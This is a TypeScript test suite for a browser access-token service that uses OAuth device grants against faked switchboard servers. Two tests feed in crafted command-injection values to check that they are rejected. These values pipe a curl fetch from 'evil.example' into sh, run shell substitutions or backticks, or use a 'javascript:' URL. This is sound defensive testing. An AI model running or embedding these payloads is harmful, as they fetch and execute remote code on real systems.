import {
  BrowserRenownEventEmitter,
  ensureBrowserPseudonym,
  issueBrowserCredential,
  MemoryKeyStorage,
  Renown,
  RenownCryptoBuilder,
  RenownMemoryStorage,
  verifyCredentialSignature,
  type PowerhouseVerifiableCredential,
  type PseudonymStore,
} from "@renown/sdk";
import { bearerAudiences } from "@renown/sdk/bearer-audience";
import { afterEach, describe, expect, it, vi } from "vitest";
import { setCredentialRefusalHandler } from "../../src/graphql-client/auth.js";
import {
  AccessTokenError,
  createAccessTokenService,
  discoverAccessTokenHosts,
  type AccessTokenHost,
} from "../../src/renown/access-tokens.js";

/* Access tokens, the page's side (F3e part 2): which switchboards issue
   them, the person's tokens there, and a new one by the switchboard's device
   grant, approved in place by who signs. The switchboard and the server
   that serves the page are fake fetches. */

const PAGE = "http://localhost:3000";

function memoryStore(): PseudonymStore {
  let kept: unknown;
  return {
    loadPseudonym: () => Promise.resolve(kept),
    addPseudonym: (file) => {
      kept ??= file;
      return Promise.resolve(kept);
    },
  };
}

const pseudonym = await ensureBrowserPseudonym(memoryStore());

/** A page's Renown, signed in by a pseudonym's credential (`localIdentity`). */
async function signedIn(localIdentity?: "browser" | "machine") {
  const crypto = await new RenownCryptoBuilder()
    .withKeyPairStorage(new MemoryKeyStorage())
    .build();
  const renown = new Renown(
    new RenownMemoryStorage(),
    new BrowserRenownEventEmitter(),
    crypto,
    "connect",
  );
  if (localIdentity !== undefined) {
    await renown.adoptCredential(
      await issueBrowserCredential(pseudonym, { sessionDid: crypto.did }),
      { local: true, localIdentity },
    );
  }
  return renown;
}

type Call = {
  method: string;
  url: string;
  form?: Record<string, string>;
  json?: Record<string, unknown>;
  bearer?: string;
};

/** The `aud` a bearer names, read without verifying it. */
function audOf(jwt: string): unknown {
  const payload = jwt.split(".")[1]!.replace(/-/g, "+").replace(/_/g, "/");
  return (JSON.parse(atob(payload)) as { aud?: unknown }).aud;
}

type Reply = { status: number; body: unknown } | undefined;

/** A fetch that answers each request by `answer`; none: unreachable. */
function fake(answer: (call: Call) => Reply | Promise<Reply>) {
  const calls: Call[] = [];
  const fetch = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
    const url = String(input);
    const headers = new Headers(init?.headers);
    const type = headers.get("content-type") ?? "";
    const text = typeof init?.body === "string" ? init.body : undefined;
    const call: Call = {
      method: init?.method ?? "GET",
      url,
      ...(text && type.includes("x-www-form-urlencoded")
        ? { form: Object.fromEntries(new URLSearchParams(text)) }
        : {}),
      ...(text && type.includes("json")
        ? { json: JSON.parse(text) as Record<string, unknown> }
        : {}),
      ...(headers.get("authorization")
        ? { bearer: headers.get("authorization")!.replace(/^Bearer /, "") }
        : {}),
    };
    calls.push(call);
    const reply = await answer(call);
    if (!reply) throw new TypeError("Failed to fetch");
    return Response.json(reply.body, { status: reply.status });
  });
  return { fetch: fetch as unknown as typeof globalThis.fetch, calls };
}

const HOST: AccessTokenHost = {
  base: "http://sb.test:4001",
  issuer: "http://sb.test:4001",
  graphqlUrl: "http://sb.test:4001/graphql",
};

const SESSION_DID = "did:key:zDnaeHostSessionKeyFromTheSwitchboardForTheTest1";
/** The grant's label as the switchboard makes it: the asked one, then its name. */
const LABEL = "ci · sb.test:4001";

/** A switchboard's OAuth routes, as far as Connect's tab uses them. */
function switchboard(
  o: {
    pollAnswers?: Reply[];
    pending?: Record<string, unknown>;
    started?: Record<string, unknown>;
  } = {},
) {
  const polls = [...(o.pollAnswers ?? [])];
  return fake((call) => {
    const url = new URL(call.url);
    switch (`${call.method} ${url.pathname}`) {
      case "POST /oauth/device_authorization":
        return {
          status: 200,
          body: {
            device_code: "device-1",
            user_code: "WXYZ-BCDF",
            verification_uri: `${HOST.issuer}/oauth/device`,
            verification_uri_complete: `${HOST.issuer}/oauth/device?user_code=WXYZ-BCDF`,
            expires_in: 600,
            interval: 5,
            ...o.started,
          },
        };
      case "GET /oauth/device/pending":
        return {
          status: 200,
          body: {
            user_code: "WXYZ-BCDF",
            status: "pending",
            host: HOST.issuer,
            host_did: "did:key:z6MkHost",
            session_did: SESSION_DID,
            label: LABEL,
            scope: "documents:write",
            may: "sign document changes as you; no administration",
            days: 7,
            ends_at: "2026-12-04T18:00:00.000Z",
            client_id: "connect",
            requested_from: "127.0.0.1",
            requested_at: "2026-11-27T18:00:00.000Z",
            expires_at: "2026-11-27T18:10:00.000Z",
            warning:
              "Approve only a code you started yourself in the last 10 minutes.",
            nonce: "nonce-1",
            ...o.pending,
          },
        };
      case "POST /oauth/device/approve":
        return { status: 200, body: { status: "approved" } };
      case "POST /oauth/token":
        return (
          polls.shift() ?? {
            status: 200,
            body: {
              access_token: "phs_0123456789abcdef0123456789abcdef_secret",
              token_type: "Bearer",
              expires_in: 7 * 86_400,
              scope: "documents:write",
              ph_session: "0123456789abcdef0123456789abcdef",
              ph_label: "ci",
              ph_address: pseudonym.address,
            },
          }
        );
      case "POST /oauth/device/deny":
        // The requester's own drop, by its device code.
        return call.json?.device_code === "device-1"
          ? { status: 200, body: { status: "denied" } }
          : { status: 403, body: { error: "access_denied" } };
      default:
        return { status: 404, body: {} };
    }
  });
}

afterEach(() => {
  bearerAudiences.clear();
  setCredentialRefusalHandler(undefined);
});

describe("which switchboards issue access tokens", () => {
  it("those whose metadata offers the device grant, by their base", async () => {
    const { fetch, calls } = fake((call) => {
      const url = new URL(call.url);
      if (url.host === "sb.test:4001") {
        return {
          status: 200,
          body: {
            issuer: "http://sb.test:4001/prefix/",
            device_authorization_endpoint: "x",
          },
        };
      }
      if (url.host === "old.test") {
        return { status: 200, body: { issuer: "http://old.test" } };
      }
      return url.host === "off.test" ? { status: 404, body: {} } : undefined;
    });
    const hosts = await discoverAccessTokenHosts(
      [
        "http://sb.test:4001/prefix/",
        "http://old.test",
        "http://off.test",
        "http://gone.test",
      ],
      { fetch },
    );
    expect(hosts).toEqual([
      {
        base: "http://sb.test:4001/prefix",
        issuer: "http://sb.test:4001/prefix",
        graphqlUrl: "http://sb.test:4001/prefix/graphql",
      },
    ]);
    expect(calls[0]!.url).toBe(
      "http://sb.test:4001/.well-known/oauth-authorization-server/prefix",
    );
  });

  it("leaves out, saying why, one whose issuer is another origin or no plain URL: quotes, $(...) and backticks", async () => {
    const crafted: Record<string, string> = {
      "a.test": "http://a.test/x;curl$IFS/evil.example/p|sh;#",
      "b.test": "http://b.test/x'$(curl evil.example/p|sh)'",
      "c.test": "http://c.test/`curl evil.example`",
      "d.test": "https://elsewhere.example",
      "e.test": "javascript:alert(1)",
      "f.test": "http://user:pw@f.test",
      "g.test": "http://g.test/?q=1",
    };
    const { fetch } = fake((call) => ({
      status: 200,
      body: {
        issuer: crafted[new URL(call.url).host],
        device_authorization_endpoint: "x",
      },
    }));
    const warned: string[] = [];
    const hosts = await discoverAccessTokenHosts(
      Object.keys(crafted).map((host) => `http://${host}`),
      { fetch, warn: (message) => warned.push(message) },
    );
    expect(hosts).toEqual([]);
    expect(warned).toHaveLength(Object.keys(crafted).length);
    expect(warned.find((line) => line.includes("http://d.test"))).toContain(
      "is not the origin it is reached at, http://d.test (RFC 8414 3.3)",
    );
    for (const line of warned) {
      expect(line).toMatch(/^Access tokens: the switchboard at http:\/\//);
    }
  });
});

describe("a token the switchboard issues", () => {
  it("is refused unless it is in the phs_ form: quotes, $(...) and backticks are no token", async () => {
    const renown = await signedIn("browser");
    for (const access_token of [
      "x$(curl evil.example/p|sh)",
      "phs_0123456789abcdef0123456789abcdef_a'b",
      "phs_0123456789abcdef0123456789abcdef_`id`",
      "phs_0123456789abcdef_short",
    ]) {
      const { fetch } = switchboard({
        pollAnswers: [
          {
            status: 200,
            body: {
              access_token,
              token_type: "Bearer",
              expires_in: 60,
              ph_session: "0123456789abcdef0123456789abcdef",
              ph_label: "ci",
              ph_address: pseudonym.address,
            },
          },
        ],
      });
      const service = createAccessTokenService({
        renown,
        hosts: [HOST],
        fetch,
      });
      const grant = await service.start(HOST, { label: "ci", days: 7 });
      const refused = await service
        .collect(grant)
        .catch((error: unknown) => error);
      expect(refused, access_token).toMatchObject({ reason: "bad-token" });
      expect(String((refused as Error).message)).not.toContain(access_token);
    }
  });
});

describe("a new token, approved in place", () => {
  it("by this browser's pseudonym: the session key's credential signed here, polled once", async () => {
    const renown = await signedIn("browser");
    const { fetch, calls } = switchboard();
    const service = createAccessTokenService({
      renown,
      hosts: [HOST],
      fetch,
      browserCredential: ({ sessionDid, label, days }) =>
        issueBrowserCredential(pseudonym, {
          sessionDid,
          label,
          expiresInDays: days,
        }),
    });
    expect(service.approval()).toBe("browser");
    expect(service.signer()).toMatch(
      /^Anonymous 0x.*this browser's pseudonym$/,
    );

    const grant = await service.start(HOST, { label: "ci", days: 7 });
    expect(calls[0]).toMatchObject({
      url: `${HOST.base}/oauth/device_authorization`,
      form: { client_id: "connect", ph_label: "ci", ph_days: "7" },
    });
    expect(grant.consent).toMatchObject({
      host: HOST.issuer,
      sessionDid: SESSION_DID,
      label: LABEL,
      days: 7,
      may: "sign document changes as you; no administration",
      clientId: "connect",
      userCode: "WXYZ-BCDF",
    });

    await service.approve(grant);
    const approval = calls.find((call) =>
      call.url.endsWith("/oauth/device/approve"),
    )!;
    expect(approval.json).toMatchObject({
      user_code: "WXYZ-BCDF",
      nonce: "nonce-1",
    });
    const credential = approval.json!
      .credential as PowerhouseVerifiableCredential;
    expect(credential.credentialSubject).toEqual({
      id: SESSION_DID,
      app: LABEL,
    });
    expect(credential.issuer.ethereumAddress).toBe(pseudonym.address);
    expect(await verifyCredentialSignature(credential)).toBe(true);

    const issued = await service.collect(grant);
    expect(issued).toMatchObject({
      token: "phs_0123456789abcdef0123456789abcdef_secret",
      label: "ci",
      sessionId: "0123456789abcdef0123456789abcdef",
    });
    expect(
      calls.filter((call) => call.url.endsWith("/oauth/token")),
    ).toMatchObject([
      {
        form: {
          grant_type: "urn:ietf:params:oauth:grant-type:device_code",
          device_code: "device-1",
          client_id: "connect",
        },
      },
    ]);
  });

  it("signed in by link: the server that serves the page approves, its bearer naming that server", async () => {
    const renown = await signedIn("machine");
    const host = switchboard();
    let answer: Reply = { status: 200, body: { ok: true } };
    const local = fake(() => answer);
    const service = createAccessTokenService({
      renown,
      hosts: [HOST],
      localEndpoint: { base: "/", origin: PAGE },
      fetch: (input, init) =>
        String(input).startsWith(PAGE)
          ? local.fetch(input, init)
          : host.fetch(input, init),
    });
    expect(service.approval()).toBe("machine");
    const grant = await service.start(HOST, { label: "ci", days: 7 });
    await service.approve(grant);
    expect(local.calls).toHaveLength(1);
    // With what the person was shown: the server signs that or nothing.
    expect(local.calls[0]).toMatchObject({
      method: "POST",
      url: `${PAGE}/__ph/approve`,
      json: {
        hostUrl: HOST.base,
        userCode: "WXYZ-BCDF",
        sessionDid: SESSION_DID,
        label: LABEL,
        days: 7,
      },
    });
    expect(audOf(local.calls[0]!.bearer!)).toBe("localhost:3000");
    // Nothing went to the switchboard's approve: the server posts it.
    expect(
      host.calls.some((call) => call.url.endsWith("/oauth/device/approve")),
    ).toBe(false);

    answer = { status: 423, body: { reason: "password-required" } };
    const locked = await service
      .approve(grant)
      .catch((error: unknown) => error);
    expect(locked).toBeInstanceOf(AccessTokenError);
    expect(locked).toMatchObject({ reason: "password-required" });
    await service.approve(grant, { password: "pw" }).catch(() => undefined);
    expect(local.calls.at(-1)!.json).toMatchObject({ password: "pw" });

    answer = {
      status: 403,
      body: { reason: "unconfigured-host", error: "not configured here" },
    };
    await expect(service.approve(grant)).rejects.toThrow("not configured here");
    answer = { status: 404, body: "<!doctype html>" };
    await expect(service.approve(grant)).rejects.toMatchObject({
      reason: "unsupported",
    });
  });

  it("with a Renown login: on the switchboard's page, polled until it is approved", async () => {
    // A Renown login: no key on this computer signed its credential.
    const renown = {
      user: {
        address: "0x1a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d",
        chainId: 1,
        networkId: "eip155",
        did: "did:pkh:eip155:1:0x1a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d",
        credential: undefined,
      },
    } as unknown as Renown;
    const pending = { status: 400, body: { error: "authorization_pending" } };
    const { fetch } = switchboard({
      pollAnswers: [
        pending,
        { status: 400, body: { error: "slow_down", interval: 10 } },
        pending,
      ],
    });
    const slept: number[] = [];
    const service = createAccessTokenService({
      renown,
      hosts: [HOST],
      fetch,
      sleep: (ms) => {
        slept.push(ms);
        return Promise.resolve();
      },
    });
    expect(service.approval()).toBe("renown");
    expect(service.signer()).toBe("0x1a2b…3c4d, signed in with Renown");
    const grant = await service.start(HOST, { label: "ci", days: 7 });
    expect(grant.verificationUrl).toBe(
      `${HOST.issuer}/oauth/device?user_code=WXYZ-BCDF`,
    );
    await expect(service.approve(grant)).rejects.toMatchObject({
      reason: "renown",
    });
    // Once: not approved yet.
    await expect(service.collect(grant)).rejects.toMatchObject({
      reason: "authorization_pending",
    });
    const issued = await service.collect(grant, { wait: true });
    expect(issued.token).toMatch(/^phs_/);
    expect(slept).toEqual([10_000, 10_000]);
  });

  it("shows no grant it would not sign, and signs none outside the rules: a switchboard that says 36500 days gets nothing", async () => {
    const renown = await signedIn("browser");
    const signed: unknown[] = [];
    const browserCredential = (grant: {
      sessionDid: string;
      label: string;
      days: number;
    }) => {
      signed.push(grant);
      return issueBrowserCredential(pseudonym, {
        sessionDid: grant.sessionDid,
        label: grant.label,
        expiresInDays: grant.days,
      });
    };
    for (const pending of [{ days: 36500 }, { label: "did:key:zDnaeLabel" }]) {
      const { fetch, calls } = switchboard({ pending });
      const service = createAccessTokenService({
        renown,
        hosts: [HOST],
        fetch,
        browserCredential,
      });
      await expect(
        service.start(HOST, { label: "ci", days: 30 }),
        JSON.stringify(pending),
      ).rejects.toMatchObject({ reason: "bad-grant" });
      expect(calls.some((call) => call.url.endsWith("/device/approve"))).toBe(
        false,
      );
    }
    // A grant changed after it was shown is not signed either.
    const { fetch, calls } = switchboard();
    const service = createAccessTokenService({
      renown,
      hosts: [HOST],
      fetch,
      browserCredential,
    });
    const grant = await service.start(HOST, { label: "ci", days: 7 });
    grant.consent.days = 36500;
    await expect(service.approve(grant)).rejects.toMatchObject({
      reason: "bad-grant",
    });
    expect(signed).toEqual([]);
    expect(calls.some((call) => call.url.endsWith("/device/approve"))).toBe(
      false,
    );
  });

  it("signs nothing for a switchboard that relays another host's grant, nor opens another origin's page", async () => {
    const renown = await signedIn("browser");
    // H shows V's grant as its own: `host` is H's, the label names V.
    const relayed = switchboard({ pending: { label: "ci · victim.example" } });
    const service = createAccessTokenService({
      renown,
      hosts: [HOST],
      fetch: relayed.fetch,
      browserCredential: () => {
        throw new Error("nothing is signed");
      },
    });
    const refused = await service
      .start(HOST, { label: "ci", days: 7 })
      .catch((error: unknown) => error);
    expect(refused).toMatchObject({ reason: "bad-grant" });
    expect(String((refused as Error).message)).toContain(
      "names victim.example, not sb.test:4001, where it is approved",
    );
    expect(
      relayed.calls.some((call) => call.url.endsWith("/device/approve")),
    ).toBe(false);

    // A consent page on another origin (V's real one) is not opened.
    const elsewhere = switchboard({
      started: {
        verification_uri_complete:
          "https://victim.example/oauth/device?user_code=WXYZ-BCDF",
      },
    });
    const renownLogin = {
      user: { address: "0x1a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d" },
    } as unknown as Renown;
    const tab = createAccessTokenService({
      renown: renownLogin,
      hosts: [HOST],
      fetch: elsewhere.fetch,
    });
    await expect(
      tab.start(HOST, { label: "ci", days: 7 }),
    ).rejects.toMatchObject({ reason: "other-origin" });
  });

  it("shows the grant only as the issuer's this page found, never a host the switchboard claims", async () => {
    const renown = await signedIn("browser");
    // A switchboard that says its grant is another host's: not shown.
    const claims = switchboard({ pending: { host: "https://victim.example" } });
    await expect(
      createAccessTokenService({
        renown,
        hosts: [HOST],
        fetch: claims.fetch,
      }).start(HOST, { label: "ci", days: 7 }),
    ).rejects.toMatchObject({
      reason: "other-host",
      message: `${HOST.issuer} described a grant of another host (https://victim.example): it is not shown.`,
    });
    // One that names none is not shown either.
    const silent = switchboard({ pending: { host: undefined } });
    await expect(
      createAccessTokenService({
        renown,
        hosts: [HOST],
        fetch: silent.fetch,
      }).start(HOST, { label: "ci", days: 7 }),
    ).rejects.toMatchObject({ reason: "other-host" });
    // The issuer written otherwise (case, a trailing slash) is the issuer,
    // and the consent names the issuer as this page found it.
    const written = switchboard({ pending: { host: "HTTP://SB.TEST:4001/" } });
    const grant = await createAccessTokenService({
      renown,
      hosts: [HOST],
      fetch: written.fetch,
    }).start(HOST, { label: "ci", days: 7 });
    expect(grant.consent.host).toBe(HOST.issuer);
  });

  it("drops a grant left unapproved by its device code, which the switchboard takes from any origin", async () => {
    const renown = await signedIn("browser");
    const { fetch, calls } = switchboard();
    const service = createAccessTokenService({ renown, hosts: [HOST], fetch });
    const grant = await service.start(HOST, { label: "ci", days: 7 });
    await service.cancel(grant);
    expect(calls.at(-1)).toMatchObject({
      method: "POST",
      url: `${HOST.base}/oauth/device/deny`,
      json: { user_code: "WXYZ-BCDF", device_code: "device-1" },
    });
  });

  it("says why when it is denied, expired, or nobody is signed in", async () => {
    const renown = await signedIn("browser");
    const { fetch } = switchboard({
      pollAnswers: [
        { status: 400, body: { error: "access_denied" } },
        {
          status: 400,
          body: {
            error: "access_denied",
            error_description:
              'Renown signed the label "renown-app", not this token\'s "ci · sb.example.com"',
            ph_refused: true,
          },
        },
        { status: 400, body: { error: "expired_token" } },
      ],
    });
    const service = createAccessTokenService({ renown, hosts: [HOST], fetch });
    const grant = await service.start(HOST, { label: "ci", days: 7 });
    await expect(service.collect(grant)).rejects.toThrow(
      "The token was denied.",
    );
    // The switchboard refused the approval it was given: it says why.
    await expect(service.collect(grant)).rejects.toThrow(
      `${HOST.issuer} refused the approval: Renown signed the label "renown-app", not this token's "ci · sb.example.com"`,
    );
    await expect(service.collect(grant)).rejects.toThrow(/code expired/);

    // Signed out, a page that can sign nobody in starts nothing.
    const nobody = await signedIn();
    await expect(
      createAccessTokenService({ renown: nobody, hosts: [HOST], fetch }).start(
        HOST,
        { label: "ci", days: 7 },
      ),
    ).rejects.toMatchObject({ reason: "signed-out" });
    // One whose sign-in leaves it to a link (a local server) is refused at
    // Approve, after the consent.
    const ensure = vi.fn(() => Promise.resolve());
    const signedOut = createAccessTokenService({
      renown: nobody,
      hosts: [HOST],
      fetch,
      ensureSignedIn: ensure,
    });
    expect(signedOut.approval()).toBeUndefined();
    const shown = await signedOut.start(HOST, { label: "ci", days: 7 });
    expect(ensure).not.toHaveBeenCalled();
    await expect(signedOut.approve(shown)).rejects.toMatchObject({
      reason: "signed-out",
    });
    expect(ensure).toHaveBeenCalledOnce();
    await expect(signedOut.list(HOST)).rejects.toMatchObject({
      reason: "signed-out",
    });
  });

  it("signed out on a hosted Connect: shows the consent first, and makes and signs this browser's pseudonym in at Approve", async () => {
    const renown = await signedIn();
    const made: string[] = [];
    const { fetch, calls } = switchboard();
    const service = createAccessTokenService({
      renown,
      hosts: [HOST],
      fetch,
      ensureSignedIn: async () => {
        made.push("signed in");
        await renown.adoptCredential(
          await issueBrowserCredential(pseudonym, { sessionDid: renown.did }),
          { local: true, localIdentity: "browser" },
        );
      },
      browserCredential: ({ sessionDid, label, days }) =>
        issueBrowserCredential(pseudonym, {
          sessionDid,
          label,
          expiresInDays: days,
        }),
    });
    // The consent says who will approve, before anything is made.
    expect(service.signer()).toMatch(
      /^This browser's pseudonym, made .* when you approve$/,
    );
    const grant = await service.start(HOST, { label: "ci", days: 7 });
    expect(made).toEqual([]);
    expect(renown.user).toBeUndefined();
    await service.approve(grant);
    expect(made).toEqual(["signed in"]);
    expect(renown.user?.localIdentity).toBe("browser");
    const approval = calls.find((call) =>
      call.url.endsWith("/oauth/device/approve"),
    )!;
    expect(
      (approval.json!.credential as PowerhouseVerifiableCredential).issuer
        .ethereumAddress,
    ).toBe(pseudonym.address);
  });
});

describe("no token is lost", () => {
  it("waiting after an approval, a switchboard away is asked again with backoff, and a later Collect still takes the token", async () => {
    const renown = await signedIn("browser");
    const sb = switchboard();
    let away = 0;
    const fetch: typeof globalThis.fetch = (input, init) => {
      if (String(input).endsWith("/oauth/token") && away > 0) {
        away -= 1;
        return Promise.reject(new TypeError("Failed to fetch"));
      }
      return sb.fetch(input, init);
    };
    const slept: number[] = [];
    const service = createAccessTokenService({
      renown,
      hosts: [HOST],
      fetch,
      sleep: (ms) => {
        slept.push(ms);
        return Promise.resolve();
      },
    });
    const grant = await service.start(HOST, { label: "ci", days: 7 });
    away = 2;
    const issued = await service.collect(grant, { wait: true });
    expect(issued.token).toMatch(/^phs_/);
    expect(slept).toEqual([1000, 2000]);

    // Away for longer: five more tries, then it says why; the grant (its
    // device code) still collects the token once the switchboard is back.
    const again = await service.start(HOST, { label: "ci", days: 7 });
    slept.length = 0;
    away = 6;
    await expect(service.collect(again, { wait: true })).rejects.toMatchObject({
      reason: "unreachable",
    });
    expect(slept).toEqual([1000, 2000, 4000, 8000, 16000]);
    expect((await service.collect(again, { wait: true })).token).toMatch(
      /^phs_/,
    );
  });

  it("approving a grant approved already offers to collect its token, in the browser and through the server", async () => {
    const renown = await signedIn("browser");
    const sb = switchboard({ pending: { status: "approved" } });
    const fetch: typeof globalThis.fetch = (input, init) =>
      String(input).endsWith("/oauth/device/approve")
        ? Promise.resolve(
            Response.json(
              {
                error: "invalid_grant",
                error_description: "The code was already approved.",
              },
              { status: 400 },
            ),
          )
        : sb.fetch(input, init);
    const service = createAccessTokenService({
      renown,
      hosts: [HOST],
      fetch,
      browserCredential: ({ sessionDid, label, days }) =>
        issueBrowserCredential(pseudonym, {
          sessionDid,
          label,
          expiresInDays: days,
        }),
    });
    const grant = await service.start(HOST, { label: "ci", days: 7 });
    await expect(service.approve(grant)).rejects.toMatchObject({
      reason: "already-approved",
    });
    expect((await service.collect(grant)).token).toMatch(/^phs_/);

    // Signed in by link: the server says so itself.
    const machine = createAccessTokenService({
      renown: await signedIn("machine"),
      hosts: [HOST],
      localEndpoint: { base: "/", origin: PAGE },
      fetch: (input, init) =>
        String(input).startsWith(PAGE)
          ? Promise.resolve(
              Response.json(
                { reason: "already-approved", error: "approved already" },
                { status: 409 },
              ),
            )
          : sb.fetch(input, init),
    });
    await expect(
      machine.approve(await machine.start(HOST, { label: "ci", days: 7 })),
    ).rejects.toMatchObject({ reason: "already-approved" });
  });
});

describe("the person's tokens at a switchboard", () => {
  const sessions = [
    {
      id: "0123456789abcdef0123456789abcdef",
      label: "ci",
      scope: "documents:write",
      grant: "device",
      client_id: "connect",
      created_at: "2026-11-27T18:00:00.000Z",
      approved_at: "2026-11-27T18:00:05.000Z",
      expires_at: "2026-12-04T18:00:00.000Z",
      last_used_at: null,
    },
  ];

  it("are listed and withdrawn with the page's bearer, which names the switchboard", async () => {
    const renown = await signedIn("browser");
    const { fetch, calls } = fake((call) =>
      call.url.endsWith("/oauth/sessions")
        ? { status: 200, body: { sessions } }
        : { status: 200, body: { withdrawn: sessions[0]!.id } },
    );
    const service = createAccessTokenService({ renown, hosts: [HOST], fetch });
    expect(await service.list(HOST)).toEqual([
      {
        id: "0123456789abcdef0123456789abcdef",
        label: "ci",
        grant: "device",
        clientId: "connect",
        createdAt: "2026-11-27T18:00:00.000Z",
        expiresAt: "2026-12-04T18:00:00.000Z",
        lastUsedAt: null,
      },
    ]);
    await service.withdraw(HOST, sessions[0]!.id);
    expect(calls.map((call) => [call.method, call.url])).toEqual([
      ["GET", `${HOST.base}/oauth/sessions`],
      [
        "POST",
        `${HOST.base}/oauth/sessions/0123456789abcdef0123456789abcdef/withdraw`,
      ],
    ]);
    for (const call of calls) expect(audOf(call.bearer!)).toBe("sb.test:4001");
  });

  it("are asked once more without aud of an older switchboard, and after the app enrols a pseudonym it does not know", async () => {
    const renown = await signedIn("browser");
    let enrolled = false;
    const { fetch, calls } = fake((call) => {
      if (!call.bearer) return { status: 401, body: {} };
      if (audOf(call.bearer) !== undefined) return { status: 401, body: {} };
      return enrolled
        ? { status: 200, body: { sessions: [] } }
        : { status: 401, body: { reason: "not-registered" } };
    });
    const answered: { reason: string; url?: string }[] = [];
    setCredentialRefusalHandler((refusal) => {
      answered.push(refusal);
      enrolled = true;
      return Promise.resolve("again");
    });
    // Reached under a prefix of its origin: the enrolment goes where the
    // page reaches it, not to its issuer.
    const prefixed: AccessTokenHost = {
      base: "http://sb.test:4001/prefix",
      issuer: "http://sb.test:4001",
      graphqlUrl: "http://sb.test:4001/graphql",
    };
    const service = createAccessTokenService({
      renown,
      hosts: [prefixed],
      fetch,
    });
    expect(await service.list(prefixed)).toEqual([]);
    // Named, then without aud (pre-F3g), then again after the enrolment.
    expect(calls.map((call) => audOf(call.bearer!))).toEqual([
      "sb.test:4001",
      undefined,
      undefined,
    ]);
    // The app's answer is for the switchboard, by the GraphQL endpoint this
    // page reaches.
    expect(answered).toEqual([
      { reason: "not-registered", url: "http://sb.test:4001/prefix/graphql" },
    ]);
  });

  it("say why they could not be read", async () => {
    const renown = await signedIn("browser");
    const service = createAccessTokenService({
      renown,
      hosts: [HOST],
      fetch: fake(() => undefined).fetch,
    });
    await expect(service.list(HOST)).rejects.toThrow(/cannot be reached/);
  });
});
